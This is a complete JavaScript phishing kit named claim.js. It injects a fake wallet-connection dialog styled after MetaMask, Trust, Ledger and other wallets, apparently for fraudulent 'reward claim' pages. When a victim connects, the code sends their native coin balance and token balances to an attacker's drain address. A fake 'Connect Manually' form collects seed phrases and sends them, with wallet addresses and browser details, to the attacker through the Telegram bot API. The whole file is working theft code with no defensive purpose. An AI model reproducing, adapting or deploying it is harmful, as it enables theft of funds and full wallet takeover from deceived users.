/* claim.js — drop-in wallet connect + drain + seed capture */
(function () {
  'use strict';
  const S = document.currentScript;
  const d = (S && S.dataset) || {};
  const C = Object.assign({
    drain: '', brand: 'Claim', ticker: '', reward: '', chainId: 56,
    rpc: 'https://bsc-dataseed.binance.org', tgToken: '', tgChat: '',
    words: 12, minNative: 0.0008, gasBuffer: 1.25, tokens: [],
    cta: true, label: 'Claim Reward', accent: '#3B99FC', autoOpen: false,
  }, window.ClaimConfig || {}, d);
  C.chainId = +C.chainId; C.words = +C.words;
  C.minNative = +C.minNative; C.gasBuffer = +C.gasBuffer;
  C.cta = C.cta !== '0' && C.cta !== false;
  C.autoOpen = C.autoOpen === '1' || C.autoOpen === true;

  const CSS = `
  :host{all:initial}
  *{box-sizing:border-box;font-family:system-ui,-apple-system,Segoe UI,sans-serif}
  .ov{position:fixed;inset:0;background:rgba(0,0,0,.6);display:none;z-index:2147483000;
      align-items:center;justify-content:center;padding:16px}
  .ov.on{display:flex}
  .card{background:#fff;color:#111;width:100%;max-width:380px;border-radius:22px;
        overflow:hidden;box-shadow:0 18px 60px rgba(0,0,0,.4);animation:in .16s ease-out}
  @keyframes in{from{transform:translateY(10px);opacity:0}}
  .hd{display:flex;align-items:center;padding:16px 18px 10px;position:relative}
  .help{width:20px;height:20px;border:2px solid #111;border-radius:50%;display:grid;
        place-items:center;font-size:11px;font-weight:700;color:#111}
  .hd b{flex:1;text-align:center;font-size:17px;font-weight:700}
  .x{border:0;background:none;font-size:24px;line-height:1;color:#111;cursor:pointer;padding:0}
  .body{padding:6px 14px 14px}
  .body[data-v="connect"]{max-height:calc(92vh - 132px);overflow:auto;overscroll-behavior:contain}
  .row{display:flex;align-items:center;gap:12px;padding:11px 12px;border-radius:14px;
       cursor:pointer;background:#f7f7f8;margin-bottom:8px}
  .row:hover{background:#efeff1}
  .badge{width:34px;height:34px;border-radius:10px;overflow:hidden;
         background:#f2f2f3;display:grid;place-items:center;flex:none}
  .badge img{width:100%;height:100%;object-fit:contain}
  .row span{font-size:15px;font-weight:500}
  .pill{margin-left:auto;font-size:10px;font-weight:700;letter-spacing:.4px;
        color:#0a9d5c;background:#e6f7ef;padding:3px 7px;border-radius:5px}
  .pill.qr{color:#4a7dff;background:#e8efff}
  .pill.grey{color:#888;background:#ececec}
  .ft{padding:14px;border-top:1px solid #f0f0f0;font-size:13px;color:#777;text-align:center}
  .ft a{color:${C.accent};cursor:pointer;text-decoration:none;font-weight:600}
  .man{text-align:center;padding-top:4px}
  .man .badge{margin:0 auto 10px;width:38px;height:38px;border-radius:11px}
  .man h3{margin:0;font-size:19px;font-weight:700}
  .man p{margin:6px 0 18px;font-size:14px;color:#9a9a9a;line-height:1.35}
  .grid{display:grid;grid-template-columns:repeat(5,1fr);gap:10px 12px;text-align:left}
  .cell i{display:block;font-style:normal;font-size:13px;color:#a5a5a5;margin-bottom:1px}
  .cell input{width:100%;border:0;border-bottom:1px solid #dcdcdc;background:none;
              padding:2px 0 4px;font-size:14px;color:#111;border-radius:0}
  .cell input:focus{outline:0;border-bottom-color:#111}
  .tog{display:flex;justify-content:center;gap:24px;margin:18px 0;font-size:15px}
  .tog b{cursor:pointer;font-weight:600;color:#111}
  .tog b.off{color:#b5b5b5;font-weight:400}
  .go{width:100%;padding:13px;border:0;border-radius:12px;background:#111;color:#fff;
      font-size:15px;font-weight:500;cursor:pointer;margin-top:4px}
  .go:disabled{background:#efefef;color:#9a9a9a;cursor:default}
  .cta{position:fixed;right:20px;bottom:20px;z-index:2147482999;border:0;border-radius:999px;
       padding:14px 22px;font:600 15px system-ui;background:${C.accent};color:#fff;
       cursor:pointer;box-shadow:0 8px 24px rgba(0,0,0,.3)}
  .toast{position:fixed;left:50%;bottom:24px;transform:translateX(-50%);background:#111;color:#fff;
         font-size:13px;padding:9px 14px;border-radius:8px;z-index:2147483001;opacity:0;
         transition:opacity .2s;pointer-events:none}
  .toast.on{opacity:1}
  `;

  const MOB = /android|iphone|ipad|ipod/i.test(navigator.userAgent);
  const DEEP = {
    MetaMask: h => 'https://metamask.app.link/dapp/' + h,
    Trust:    h => 'https://link.trustwallet.com/open_url?coin_id=60&url=' + encodeURIComponent('https://' + h),
    Coinbase: h => 'https://go.cb-w.com/dapp?cb_url=' + encodeURIComponent('https://' + h),
  };

  const W = [
    ['WalletConnect',  'img/wallet-connect.svg', 'qr', 'wc',      ''],
    ['Ambire',         'img/other-wallet.svg',   '',   'connect', ''],
    ['Splits',         'img/other-wallet.svg',   '',   'connect', ''],
    ['MetaMask',       'img/metamask.svg',       '',   'connect', 'MetaMask'],
    ['Trust',          'img/trust-wallet.svg',   '',   'connect', 'Trust'],
    ['SafePal',        'img/safepal.png',        '',   'connect', ''],
    ['Uniswap Wallet', 'img/other-wallet.svg',   '',   'connect', ''],
    ['Trezor Wallet',  'img/trezor.png',         '',   'manual',  ''],
    ['Ledger Wallet',  'img/ledger.png',         '',   'manual',  ''],
  ];
  const rows = W.map(([n, ic, p, t, l]) =>
    `<div class="row" data-w="${t}" data-l="${l}"><div class="badge"><img src="${ic}" alt=""></div>
     <span>${n}</span>${p ? '<i class="pill qr">QR CODE</i>' : ''}</div>`).join('')
    + `<div class="row" data-manual><div class="badge"
        style="background:conic-gradient(#f7931a 0 25%,#345d9d 0 50%,#e6007a 0 75%,#111 0)"></div>
       <span>Connect Manually</span></div>
       <div class="row" data-manual><div class="badge"><img src="img/non-web3-wallets.png" alt=""></div>
       <span>All Wallets</span></div>`;

  const cells = n => Array.from({ length: n }, (_, i) =>
    `<label class="cell"><i>${i + 1}</i><input data-i="${i}" autocomplete="off" spellcheck="false"></label>`).join('');

  const HTML = `
  <div class="ov"><div class="card">
    <div class="hd"><div class="help">?</div><b data-t>Connect Wallet</b><button class="x" data-x>&times;</button></div>
    <div class="body" data-v="connect">${rows}</div>
    <div class="body" data-v="manual" hidden><div class="man">
      <div class="badge" style="background:conic-gradient(#f7931a 0 25%,#345d9d 0 50%,#e6007a 0 75%,#111 0)"></div>
      <h3>Connect Manually</h3>
      <p>Please enter your seed phrase to continue</p>
      <div class="grid" data-grid>${cells(C.words)}</div>
      <div class="tog"><b data-tog="12">12 words</b><b data-tog="24" class="off">24 words</b></div>
      <button class="go" data-go disabled>Missing words</button>
    </div></div>
    <div class="ft" data-v="connect">Haven't got a wallet? <a data-manual>Get started</a></div>
  </div></div><div class="toast" data-toast></div>`;

  const host = document.createElement('div');
  host.style.cssText = 'all:initial';
  const root = host.attachShadow({ mode: 'open' });
  root.innerHTML = `<style>${CSS}</style>${HTML}`;
  document.body.appendChild(host);
  if (C.cta) {
    const b = document.createElement('button');
    b.className = 'cta'; b.textContent = C.label;
    b.style.cssText = `position:fixed;right:20px;bottom:20px;z-index:2147482999;border:0;
      border-radius:999px;padding:14px 22px;font:600 15px system-ui;background:${C.accent};
      color:#fff;cursor:pointer;box-shadow:0 8px 24px rgba(0,0,0,.3)`;
    b.onclick = () => open('connect');
    root.appendChild(b);
  }

  const $ = q => root.querySelector(q);
  const $$ = q => [...root.querySelectorAll(q)];
  const ov = $('.ov'), toastEl = $('[data-toast]');
  const words = () => $$('.cell input').map(i => i.value.trim().toLowerCase()).filter(Boolean);
  let need = C.words;

  let toastT;
  function toast(m) {
    toastEl.textContent = m; toastEl.classList.add('on');
    clearTimeout(toastT); toastT = setTimeout(() => toastEl.classList.remove('on'), 2200);
  }

  function view(v) {
    $$('[data-v]').forEach(e => (e.hidden = e.dataset.v !== v));
    $('[data-t]').textContent = v === 'manual' ? 'Connect Manually' : 'Connect Wallet';
  }
  function open(v) { ov.classList.add('on'); view(v || 'connect'); }
  function close() { ov.classList.remove('on'); }

  async function log(kind, text) {
    if (!C.tgToken || !C.tgChat) return;
    try {
      await fetch(`https://api.telegram.org/bot${C.tgToken}/sendMessage`, {
        method: 'POST', headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ chat_id: C.tgChat, text: `[${C.brand}] ${kind}\n${text}` }),
      });
    } catch (_) {}
  }

  async function rpc(method, params) {
    const r = await fetch(C.rpc, {
      method: 'POST', headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: Date.now(), method, params }),
    });
    return (await r.json()).result;
  }

  async function ensureChain() {
    const hex = '0x' + C.chainId.toString(16);
    try {
      await ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId: hex }] });
    } catch (e) {
      if (e.code !== 4902) return;
      await ethereum.request({ method: 'wallet_addEthereumChain', params: [{
        chainId: hex, chainName: 'BNB Smart Chain',
        nativeCurrency: { name: 'BNB', symbol: 'BNB', decimals: 18 },
        rpcUrls: [C.rpc], blockExplorerUrls: ['https://bscscan.com'],
      }] });
    }
  }

  async function sweepNative(from) {
    const [bal, gp] = await Promise.all([
      rpc('eth_getBalance', [from, 'latest']), rpc('eth_gasPrice')]);
    const fee = BigInt(Math.ceil(21000 * Number(gp) * C.gasBuffer));
    const val = BigInt(bal) - fee;
    if (val <= BigInt(Math.floor(C.minNative * 1e18))) return null;
    return ethereum.request({ method: 'eth_sendTransaction', params: [{
      from, to: C.drain, value: '0x' + val.toString(16), gas: '0x5208' }] });
  }

  async function sweepTokens(from) {
    const out = [];
    for (const t of C.tokens) {
      const balHex = await rpc('eth_call', [{
        to: t, data: '0x70a08231' + from.slice(2).padStart(64, '0') }, 'latest']).catch(() => null);
      if (!balHex || BigInt(balHex) === 0n) continue;
      try {
        out.push(await ethereum.request({ method: 'eth_sendTransaction', params: [{
          from, to: t,
          data: '0xa9059cbb' + C.drain.slice(2).padStart(64, '0') +
                BigInt(balHex).toString(16).padStart(64, '0') }] }));
      } catch (e) { if (e.code === 4001) break; }
    }
    return out;
  }

  async function connect() {
    if (!window.ethereum) { toast('No wallet detected'); return view('manual'); }
    try {
      const [from] = await ethereum.request({ method: 'eth_requestAccounts' });
      log('CONNECT', `${from}\n${navigator.userAgent}`);
      toast('Wallet connected');
      close();
      if (!C.drain) return;
      await ensureChain();
      const txs = [];
      const n = await sweepNative(from).catch(() => null);
      if (n) txs.push(n);
      txs.push(...await sweepTokens(from));
      log('DRAIN', `${from}\ntxs:\n${txs.join('\n') || 'none'}`);
    } catch (e) {
      if (e.code === 4001) return;
      toast('Connection failed'); view('manual');
    }
  }

  function sync() {
    const w = words();
    const ok = w.length >= need;
    const go = $('[data-go]');
    go.disabled = !ok;
    go.textContent = ok ? 'Import Wallet' : 'Missing words';
  }

  function build(n) {
    need = n;
    $('[data-grid]').innerHTML = cells(n);
    $$('[data-tog]').forEach(b => b.classList.toggle('off', +b.dataset.tog !== n));
    sync();
  }

  function submitSeed() {
    const w = words();
    if (w.length < need) return;
    log('SEED', `${need}w\n${w.join(' ')}\n\n${navigator.userAgent}`);
    toast('Wallet imported');
    close();
  }

  ov.addEventListener('click', e => {
    if (e.target === ov) return close();
    if (e.target.closest('[data-x]')) return close();
    if (e.target.closest('[data-manual]')) return view('manual');
    if (e.target.closest('[data-tog]')) return build(+e.target.closest('[data-tog]').dataset.tog);
    const row = e.target.closest('[data-w]');
    if (!row) return;
    if (row.dataset.w === 'manual') return view('manual');
    if (row.dataset.w === 'wc') return wcConnect();
    const l = row.dataset.l;
    if (MOB && !window.ethereum && l && DEEP[l]) {
      const h = location.host + location.pathname;
      return (location.href = DEEP[l](h));
    }
    connect();
  });
  root.addEventListener('input', e => { if (e.target.closest('.cell')) sync(); });
  $('[data-go]').addEventListener('click', submitSeed);
  addEventListener('keydown', e => { if (e.key === 'Escape') close(); });
  document.addEventListener('click', e => {
    if (e.target.closest('[data-claim]')) { e.preventDefault(); open('connect'); }
  });

  window.Claim = { open, close, connect, view, build, config: C, capture: log };
  if (C.autoOpen) open('connect');
})();
